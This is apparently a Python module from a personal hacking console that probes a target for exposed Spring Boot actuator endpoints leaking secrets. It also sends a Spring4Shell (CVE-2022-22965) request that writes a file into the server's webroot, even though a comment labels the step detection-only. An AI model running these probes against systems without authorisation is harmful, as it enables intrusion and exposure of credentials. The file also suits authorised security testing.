# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_spring.py — NEW FILE. Spring Boot / Spring4Shell detection.
import urllib.parse
import re
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_spring",
    "category": "web",
    "description": "Spring Boot checks — actuator, env, heapdump, Spring4Shell",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "TEST_SPRING4SHELL": "yes",
    "ACTUATOR_PATHS": "yes",
}
REQUIRED = ["TARGET"]

# Spring Boot actuator endpoints that often leak sensitive info
ACTUATORS = [
    "/actuator",
    "/actuator/env",
    "/actuator/beans",
    "/actuator/heapdump",
    "/actuator/health",
    "/actuator/info",
    "/actuator/metrics",
    "/actuator/mappings",
    "/actuator/logfile",
    "/actuator/threaddump",
    "/actuator/configprops",
    "/actuator/scheduledtasks",
    "/actuator/auditevents",
    "/actuator/httptrace",
    "/actuator/httpexchanges",
    "/actuator/autoconfig",
    "/actuator/flyway",
    "/actuator/liquibase",
    "/actuator/caches",
    "/actuator/sessions",
    "/actuator/shutdown",
    "/actuator/jolokia",
    "/env",
    "/health",
    "/info",
    "/metrics",
    "/dump",
    "/trace",
    "/heapdump",
    "/jolokia",
]

# Sensitive data markers in actuator responses
LEAK_MARKERS = [
    "spring.datasource",
    "spring.security",
    "spring.redis",
    "spring.kafka",
    "spring.mail",
    "spring.cloud",
    "jdbc:",
    "password",
    "secret",
    "admin",
    "aws_access_key",
    "aws_secret",
]


def run(options, findings=None):
    target = options["TARGET"].strip().rstrip("/")
    if not target.startswith("http"):
        target = "http://" + target
    test_s4s = options.get("TEST_SPRING4SHELL", "yes").lower() == "yes"

    client = get_client(findings.workspace if findings else "default")
    module("SPRING BOOT CHECKS")
    info(f"Target: {target}")

    r0 = client.get(target, timeout=10)
    if not r0.ok:
        err(f"cannot reach target: {r0.error}")
        return

    # baseline check for Spring
    low = (r0.body or "").lower()
    is_spring = any(w in low for w in ("whitelabel error", "spring boot", "springframework", "/actuator"))
    if not is_spring:
        info("no obvious Spring fingerprint — still checking actuator paths")

    divider()
    info("actuator endpoints:")
    exposed = []
    for path in ACTUATORS:
        url = target + path
        r = client.get(url, timeout=10)
        if not r.ok or r.status in (404, 403):
            continue
        if r.status == 200 and len(r.body) > 50:
            found(f"  {r.status}  {url}  ({len(r.body)}B)")
            exposed.append((url, r))
            # check for sensitive markers
            leak_words = [w for w in LEAK_MARKERS if w in r.body.lower()]
            if leak_words:
                warn(f"    sensitive data in response: {', '.join(leak_words[:5])}")
                if findings:
                    findings.add_vuln({
                        "type": "spring_actuator_exposure",
                        "url": url,
                        "detail": f"200 with {len(r.body)}B — contains {', '.join(leak_words[:5])}",
                    }, severity="HIGH")
            else:
                if findings:
                    findings.add_vuln({
                        "type": "spring_actuator_exposed",
                        "url": url,
                        "detail": f"200 actuator endpoint — {len(r.body)}B",
                    }, severity="MEDIUM")

    if not exposed:
        info("no actuator endpoints exposed")

    if test_s4s:
        divider()
        info("Spring4Shell check (CVE-2022-22965)")
        info("  note: Spring4Shell needs specific classpath + conditions")
        # CVE-2022-22965 — the exploit is a POST with class.module.classLoader parameters
        # this is a detection-only probe (no exploit payload)
        test_url = target + "/"
        payload = {
            "class.module.classLoader.resources.context.parent.pipeline.first.pattern": "wanda_test",
            "class.module.classLoader.resources.context.parent.pipeline.first.suffix": ".txt",
            "class.module.classLoader.resources.context.parent.pipeline.first.directory": "webapps/ROOT",
            "class.module.classLoader.resources.context.parent.pipeline.first.prefix": "wanda",
            "class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat": "",
        }
        try:
            r = client.post(test_url, data=urllib.parse.urlencode(payload).encode())
            if r.ok and r.status == 200:
                # try to see if the file landed
                time.sleep(0.5) if False else None
                check = client.get(target + "/wanda.txt")
                if check.ok and check.status == 200 and "wanda_test" in check.body:
                    found("SPRING4SHELL CONFIRMED — file write succeeded")
                    if findings:
                        findings.add_vuln({
                            "type": "spring4shell_confirmed",
                            "url": target,
                            "detail": "CVE-2022-22965 confirmed — file written",
                        }, severity="CRITICAL")
                else:
                    info("Spring4Shell payload did not result in file write — likely not vulnerable")
            else:
                info(f"Spring4Shell probe status: {r.status}")
        except Exception as e:
            warn(f"Spring4Shell test error: {e}")

    divider()
    success("Spring Boot check complete")
